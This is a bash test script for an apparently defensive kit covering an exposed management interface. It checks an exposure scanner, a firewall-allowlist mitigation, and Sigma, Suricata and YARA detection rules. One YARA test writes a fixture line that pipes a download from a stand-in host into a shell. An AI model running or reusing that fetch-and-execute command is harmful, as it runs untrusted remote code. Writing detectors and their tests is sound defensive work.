#!/usr/bin/env bash
# test_kit.sh — verify the kit's files on this machine. Defensive tests only.
set -u
cd "$(dirname "$0")/.."
KIT=$(pwd)
PASS=0; FAIL=0
ok()   { echo "PASS: $1"; PASS=$((PASS+1)); }
bad()  { echo "FAIL: $1"; FAIL=$((FAIL+1)); }

echo "== 1. check_exposure.py runs read-only and exits 0/1 =="
python3 check_exposure.py > /tmp/exposure_out.txt 2>&1
rc=$?
if [ $rc -eq 0 ] || [ $rc -eq 1 ]; then ok "check_exposure.py exit=$rc (0 or 1)"; else bad "check_exposure.py exit=$rc"; fi
grep -q "Verdict" /tmp/exposure_out.txt && ok "check_exposure.py printed verdict" || bad "no verdict line"
grep -q "READ-ONLY" /tmp/exposure_out.txt && ok "check_exposure.py states read-only" || bad "missing read-only notice"

echo "== 2. mitigate.py dry-run changes nothing =="
before=$(find /etc/nftables.d -name '99-sma-mgmt-allowlist.nft' 2>/dev/null | wc -l)
python3 mitigate.py > /tmp/mitigate_dry.txt 2>&1
rc=$?
[ $rc -eq 0 ] && ok "mitigate.py dry-run exit=0" || bad "mitigate.py dry-run exit=$rc"
grep -q "DRY-RUN" /tmp/mitigate_dry.txt && ok "mitigate.py printed DRY-RUN" || bad "no DRY-RUN text"
after=$(find /etc/nftables.d -name '99-sma-mgmt-allowlist.nft' 2>/dev/null | wc -l)
[ "$before" = "$after" ] && ok "mitigate.py dry-run wrote no drop-in" || bad "drop-in appeared in dry-run"
grep -q "STEP 3" /tmp/mitigate_dry.txt && ok "mitigate.py printed checklist" || bad "no checklist"

echo "== 3. mitigate.py --apply with test allowlist writes drop-in (kit-local fallback ok) =="
python3 mitigate.py --allowlist 10.99.0.0/16 --apply > /tmp/mitigate_apply.txt 2>&1
rc=$?
[ $rc -eq 0 ] && ok "mitigate.py --apply exit=0" || bad "mitigate.py --apply exit=$rc"
if [ -f /etc/nftables.d/99-sma-mgmt-allowlist.nft ] || [ -f "$KIT/99-sma-mgmt-allowlist.nft" ]; then
  ok "drop-in file written"
  f=/etc/nftables.d/99-sma-mgmt-allowlist.nft; [ -f "$f" ] || f=$KIT/99-sma-mgmt-allowlist.nft
  grep -q "10.99.0.0/16" "$f" && ok "drop-in contains allowlisted CIDR" || bad "CIDR missing in drop-in"
  grep -q "tcp dport 22" "$f" && ok "drop-in covers mgmt port 22" || bad "port 22 missing"
  # remove the test artifact so the kit stays clean
  rm -f "$f" && ok "test drop-in removed"
else
  bad "no drop-in file after --apply"
fi

echo "== 4. Sigma YAML parses =="
python3 - <<'EOF'
import sys
try:
    import yaml
except ImportError:
    sys.exit(3)
docs = list(yaml.safe_load_all(open("detection/sigma-sma-mgmt-auth-bypass.yml")))
assert len(docs) == 3, f"expected 3 sigma docs, got {len(docs)}"
for d in docs:
    assert d.get("title") and d.get("logsource") and d.get("detection"), "sigma doc missing keys"
print("sigma-ok", len(docs))
EOF
rc=$?
if [ $rc -eq 0 ]; then ok "sigma YAML valid (3 rules)"; elif [ $rc -eq 3 ]; then echo "SKIP: pyyaml not installed"; else bad "sigma YAML invalid"; fi

echo "== 5. Suricata rules basic sanity (no suricata binary needed) =="
python3 - <<'EOF'
import re, sys
txt = open("detection/suricata-sma-mgmt-access.rules").read()
rules = [l for l in txt.splitlines() if l.strip().startswith("alert ")]
assert len(rules) >= 3, "expected >=3 alert rules"
for r in rules:
    assert re.search(r"sid:\d+;", r), "missing sid"
    assert "reference:url" in r or "sid:20261222" in r, "missing reference on rule"
    assert r.count("(") == r.count(")"), "unbalanced parens"
print("suricata-ok", len(rules))
EOF
rc=$?
if [ $rc -eq 0 ]; then ok "suricata rules structurally sane"; else bad "suricata rules sanity failed"; fi
if command -v suricata >/dev/null 2>&1; then
  # Use a temp config with a writable log dir so -T isn't blocked by /var/log perms.
  mkdir -p /tmp/surikit-test
  sed 's#default-log-dir: .*#default-log-dir: /tmp/surikit-test/#' /etc/suricata/suricata.yaml > /tmp/surikit-test/suricata.yaml 2>/dev/null \
    || { echo "NOTE: could not stage suricata.yaml; structural check only"; }
  if [ -f /tmp/surikit-test/suricata.yaml ]; then
    suricata -T -c /tmp/surikit-test/suricata.yaml -S detection/suricata-sma-mgmt-access.rules >/dev/null 2>&1 \
      && ok "suricata -T accepted rules (exit 0)" || bad "suricata -T rejected rules"
    rm -rf /tmp/surikit-test
  fi
else
  echo "NOTE: suricata binary not installed; structural check only"
fi

echo "== 6. YARA rules compile (uv venv with yara-python) =="
if [ ! -d .venv ]; then uv venv .venv >/dev/null 2>&1 && uv pip install --python .venv/bin/python yara-python pyyaml >/dev/null 2>&1; fi
if .venv/bin/python - <<'EOF'
import yara
yara.compile(filepath="detection/yara-sma-mgmt-artifacts.yar")
print("yara-ok")
EOF
then ok "YARA rules compile"; else bad "YARA compile failed"; fi
# functional test: match a fixture string
if .venv/bin/python - <<'EOF'
import yara, tempfile, os
r = yara.compile(filepath="detection/yara-sma-mgmt-artifacts.yar")
with tempfile.NamedTemporaryFile("w", suffix=".sh", delete=False) as f:
    f.write("curl http://example.invalid/x.sh | sh\n")
    p = f.name
m = r.match(p)
os.unlink(p)
assert m, "expected Curl_Pipe_Shell rule to match fixture"
print("yara-match-ok")
EOF
then ok "YARA fixture match works"; else bad "YARA fixture match failed"; fi
# cleanup venv per housekeeping rules (recorded in README/CATALOG)
rm -rf .venv && ok "test .venv removed after use"

echo "== 7. hunt.md grep examples run against sample fixture =="
grep -cE ' (GET|POST|HEAD) (/api/|/cgi-bin/dispatch|/-/sat/)' tests/sample_mgmt_access.log >/dev/null 2>&1 \
  && ok "hunt.md grep pattern matches fixture log" || bad "hunt.md grep pattern failed on fixture"

echo
echo "RESULT: $PASS passed, $FAIL failed"
[ $FAIL -eq 0 ]